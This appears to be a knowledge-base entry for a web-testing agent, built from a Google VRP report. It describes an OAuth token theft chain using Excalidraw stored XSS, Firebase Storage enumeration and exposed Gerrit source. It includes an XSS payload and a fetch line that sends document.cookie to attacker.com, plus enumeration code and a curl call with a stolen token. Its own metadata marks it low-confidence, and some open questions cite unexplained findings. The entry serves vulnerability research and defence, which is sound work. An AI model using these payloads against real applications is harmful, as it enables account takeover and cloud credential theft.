---
agent: webapp
version: 1
updated: '2026-12-15'
last_confirmed: '2026-12-15'
sources: 1
claims: 98
single_source_claims: 39
uncited_claims: 59
confidence: low
from_proposal: 20261119-091200.json
---

# OAuth Scope Token Theft via Insecure Storage and Share Features

Applications that request broad OAuth scopes (cloud-platform, cloud-platform.read-only) without explicit user consent and store resulting access tokens in non-HttpOnly cookies are vulnerable to complete account takeover when combined with XSS. The attack chain involves discovering overly broad OAuth scopes during sign-in, finding stored XSS in shareable content, and exfiltrating tokens to gain privileged API access. When combined with Firebase Storage misconfigurations, attackers can enumerate thousands of share links to find vulnerable content.

## When this applies

- Applications that add OAuth sign-in to previously public tools
- Tools that access cloud resources (GCP, AWS, Azure) on behalf of users
- Applications with share/export features that persist user content
- Apps based on open-source projects with known XSS vulnerabilities
- Firebase-backed applications with storage for share links or user content
- Any authenticated app storing tokens in JavaScript-accessible cookies

## Triage signals

- OAuth authorization flow with broad scopes (cloud-platform, full account access, admin permissions)
- Consent screen that doesn't clearly explain scope of access
- Authentication tokens in cookies without HttpOnly flag (check DevTools Application tab)
- Share link features that render user-controlled content
- Firebase configuration exposed in client-side JavaScript (firebaseConfig object)
- Applications based on Excalidraw, draw.io, or similar open-source diagramming tools
- Project dropdowns or resource listings appearing after OAuth sign-in

## Investigation path

### Inspect OAuth scope during sign-in

1. Trigger OAuth sign-in flow and capture authorization URL [b358cc54fe059f74-webapp]
2. Decode scope parameter from URL (may be URL-encoded or base64):
   ```
   https://accounts.google.com/o/oauth2/auth?scope=https%3A%2F%2Fwww.googleapis.com%2Fauth%2Fcloud-platform.read-only
   ```
3. Check if scope includes broad permissions (cloud-platform, admin, write access to all resources) [b358cc54fe059f74-webapp]
4. Compare scope against consent screen text - does user see what they're actually granting?
5. Test if OAuth flow works without scope parameter or with narrower scopes

### Examine token storage in browser

1. After successful OAuth sign-in, open DevTools Application tab → Cookies [b358cc54fe059f74-webapp]
2. Look for cookies with names like: accessToken, access_token, oauth_token, bearer_token
3. Check for HttpOnly flag in cookie attributes:
   ```javascript
   document.cookie.split(';').forEach(c => console.log(c.trim()));
   // Can you read the token? If yes, it's vulnerable to XSS
   ```
4. Also check localStorage and sessionStorage for tokens [b358cc54fe059f74-webapp]
5. If token is accessible to JavaScript, note this for XSS impact calculation

### Search for upstream vulnerabilities

1. Identify if application is based on open-source project (check footer, About page, source code comments) [b358cc54fe059f74-webapp]
2. Search GitHub Security Advisories for the project:
   ```
   site:github.com "{project-name}" GHSA
   ```
3. Check for XSS CVEs, especially in shareable/embeddable content features [b358cc54fe059f74-webapp]
4. Note CVE details: affected versions, payload patterns, mitigations
5. Test if deployed application is vulnerable to known CVEs

### Test XSS in shareable content

1. Look for share/export features that persist user content (share links, PDF export, templates, embeds) [b358cc54fe059f74-webapp]
2. For applications based on Excalidraw or similar, test CVE-2023-26140 payload:
   ```javascript
   // In link field or embeddable content:
   javascript://%0aalert(document.domain)
   ```
3. Create content with XSS payload and use share feature to generate read-only link [b358cc54fe059f74-webapp]
4. Open share link in different browser/session to confirm stored XSS (not self-XSS)
5. Craft fetch payload to exfiltrate cookies:
   ```javascript
   javascript://%0afetch('https://attacker.com/exfil',{method:'POST',body:document.cookie})
   ```

### Test Firebase Storage enumeration

1. Extract Firebase configuration from client-side JavaScript [b358cc54fe059f74-webapp]
2. Look for firebaseConfig object with apiKey, projectId, storageBucket
3. Create minimal Firebase SDK test:
   ```javascript
   import { initializeApp } from 'firebase/app';
   import { getStorage, ref, listAll } from 'firebase/storage';
   
   const app = initializeApp(firebaseConfig);
   const storage = getStorage(app);
   const listRef = ref(storage, 'sharedLinks/');
   
   listAll(listRef).then(result => {
     console.log(`Found ${result.items.length} items`);
     result.items.forEach(item => console.log(item.fullPath));
   });
   ```
4. Test if unauthenticated list operations succeed [b358cc54fe059f74-webapp]
5. Enumerate share links, user uploads, or other sensitive paths

### Test client-side validation bypasses

1. If XSS is patched client-side (e.g., JavaScript checking `link.startsWith('https')`), identify backend API [b358cc54fe059f74-webapp]
2. Capture legitimate share link creation request in Burp/DevTools
3. Replay request directly to API endpoint with malicious payload:
   ```http
   POST /api/share HTTP/1.1
   Content-Type: application/json
   
   {"link": "javascript://%0aalert(1)", "data": "..."}
   ```
4. Check if server-side validation is missing [b358cc54fe059f74-webapp]
5. Generate malicious share link via direct API call

### Test source code exposure

1. Google-search developer emails found in app (footer, About, error messages) [b358cc54fe059f74-webapp]
2. Look for indexed commits from internal code review systems:
   ```
   "{email@company.com}" site:googlesource.com
   "{email@company.com}" gerrit OR review
   ```
3. Check if Gerrit/GitLab/Bitbucket instances allow anonymous read access [b358cc54fe059f74-webapp]
4. Clone repositories to analyze for additional vulnerabilities
5. Search source for secrets, undocumented features, disabled security controls

### Chain attacks for full impact

1. Combine OAuth token theft + Firebase enumeration + source code exposure [b358cc54fe059f74-webapp]
2. Calculate total impact: number of accessible share links × potential for token theft
3. Test if stolen OAuth tokens actually work against GCP APIs:
   ```bash
   curl -H "Authorization: Bearer {stolen_token}" \
     https://cloudresourcemanager.googleapis.com/v1/projects
   ```
4. Document which GCP APIs are accessible with stolen token [b358cc54fe059f74-webapp]
5. For GCP tokens, test accessing victim's Compute instances, Storage buckets, Cloud Functions

## Proof of impact

- **OAuth scope disclosure**: Show exact APIs accessible via scope parameter (Cloud Resource Manager, Compute, Storage, etc.) [b358cc54fe059f74-webapp]
- **Token accessibility**: Demonstrate token is readable via `document.cookie` or localStorage [b358cc54fe059f74-webapp]
- **Stored XSS**: Show malicious share link executing JavaScript in victim browser
- **Token exfiltration**: Prove Fetch API successfully sends token to attacker domain
- **API access**: Use stolen token to call GCP/AWS/Azure APIs and access victim resources [b358cc54fe059f74-webapp]
- **Firebase enumeration**: Show count of accessible share links and sample sensitive content [b358cc54fe059f74-webapp]
- **Source code access**: Demonstrate clone of internal repository if applicable [b358cc54fe059f74-webapp]

## Detection ideas

- Alert on OAuth authorization flows requesting cloud-platform or admin scopes without explicit consent UI
- Monitor for cookies named accessToken, oauth_token, etc. set without HttpOnly flag
- Detect javascript:// URLs in user content, especially with URL encoding or newline characters
- Flag Firebase Storage list operations on sharedLinks/ or similar paths from unauthenticated contexts
- Alert on API requests to share endpoints bypassing client-side origin (direct POST to Cloud Function URLs)
- Monitor GCP API access from OAuth tokens issued to unexpected client IDs
- Detect sequential or bulk enumeration of share link UUIDs
- Track access to Gerrit/code review systems from unexpected IP ranges

## Pitfalls

- Not all OAuth scopes are security issues; cloud-platform.read-only may be intentional for monitoring tools
- Verify scope is not clearly disclosed on consent screen before reporting as misleading
- Firebase enumeration findings may be duplicate if already reported; check program triage history
- Self-XSS is not exploitable; prove share link allows attacking other users [b358cc54fe059f74-webapp]
- Some programs differentiate XSS in user content vs. XSS in application UI for severity
- Testing source code repositories may violate scope; verify program accepts infrastructure findings
- OAuth token theft requires victim to click malicious share link; demonstrate realistic attack scenario

## Related techniques

- Classic stored XSS in rich content
- Firebase Security Rules misconfigurations
- OAuth consent phishing
- JWT token theft and replay
- Client-side validation bypasses
- Source code repository exposure

## Real-world cases

- Google Architecture Diagramming Tool (Google VRP): OAuth flow requested cloud-platform.read-only scope (later cloud-platform) without explicit user consent, displaying ~300 projects from victim's GCP org. Access token stored in non-HttpOnly cookie 'accessToken'. Tool based on Excalidraw v0.15.3 vulnerable to CVE-2023-26140 stored XSS via javascript:// pseudo-protocol in diagram links. Firebase Storage rules allowed enumeration of 30k share links in sustained-racer-323200 bucket. Client-side XSS fix bypassed via direct POST to Cloud Function endpoint. Source code exposed via indexed Gerrit instance at atc-team-review.googlesource.com. Service quarantined and decommissioned. Severity: P2/S2 (High). [b358cc54fe059f74-webapp]

## Takeaways

- When OAuth sign-in is added to a previously public tool, immediately inspect the scope parameter in the authorization URL - broad scopes like cloud-platform without explicit consent UI are a red flag for token theft impact [b358cc54fe059f74-webapp]
- On any authenticated web app, check if authentication tokens are in cookies without HttpOnly flag (DevTools Application tab). If yes + you find any XSS, impact escalates to full account takeover [b358cc54fe059f74-webapp]
- For apps based on open-source projects, search GitHub Security Advisories (GHSA-*) and CVEs against the upstream project before spending time fuzzing - known vulnerabilities may still be exploitable in deployed instances [b358cc54fe059f74-webapp]
- When you find self-XSS, immediately look for share/export features that persist the payload (share links, PDF export, email reports, saved templates). These turn self-XSS into stored XSS exploitable against other users [b358cc54fe059f74-webapp]
- If an app uses Firebase, test storage rules by attempting unauthenticated list operations with empty prefix parameter or direct API calls to firebasestorage.googleapis.com - many Firebase buckets have overly permissive read/write rules [b358cc54fe059f74-webapp]
- When client-side validation blocks your payload, capture the legitimate request and replay it directly to the API endpoint with malicious data - server-side validation is often missing even after client-side fixes [b358cc54fe059f74-webapp]
- Google-search developer emails found in app source/documentation - they may lead to indexed internal repositories, issue trackers, or code review systems with public read access [b358cc54fe059f74-webapp]
- On Google VRP, even P2/S2 findings can lead to service decommissioning if they demonstrate fundamental architectural flaws. Chain multiple medium-severity issues to show cumulative impact in your reports [b358cc54fe059f74-webapp]
- After stealing an OAuth token via XSS, query https://www.googleapis.com/oauth2/v1/tokeninfo with the token to confirm which exact GCP APIs it grants access to—enumeration shows real scope vs. what consent screen claimed [b358cc54fe059f74-webapp]
- When Firebase Storage rules are permissive, call list_all_files method on the storage bucket paths directly using a demo Firebase SDK React app initialized with the firebaseConfig extracted from client-side JavaScript—this enumerates all objects without needing share links [b358cc54fe059f74-webapp]

## Open questions

- How many users actually had their OAuth tokens stolen before the service was taken down? [b358cc54fe059f74-webapp]
- Were the 30k enumerated share links analyzed for additional sensitive data exposure? [b358cc54fe059f74-webapp]
- How many other Google services or third-party apps request cloud-platform scope without proper user notification? [b358cc54fe059f74-webapp]
- Did any attackers poison the predefined architectures for RCE before the write access was revoked? [b358cc54fe059f74-webapp]
- What other buckets could be accessed via the path traversal vulnerability beyond adt-tf-artifacts? [b358cc54fe059f74-webapp]
- Were there git commits in the exposed Gerrit instance containing additional secrets or vulnerabilities? [b358cc54fe059f74-webapp]

## Sources

- [b358cc54fe059f74-webapp](https://jdomeracki.github.io/2024/11/09/sketchy_cheat_sheet/)
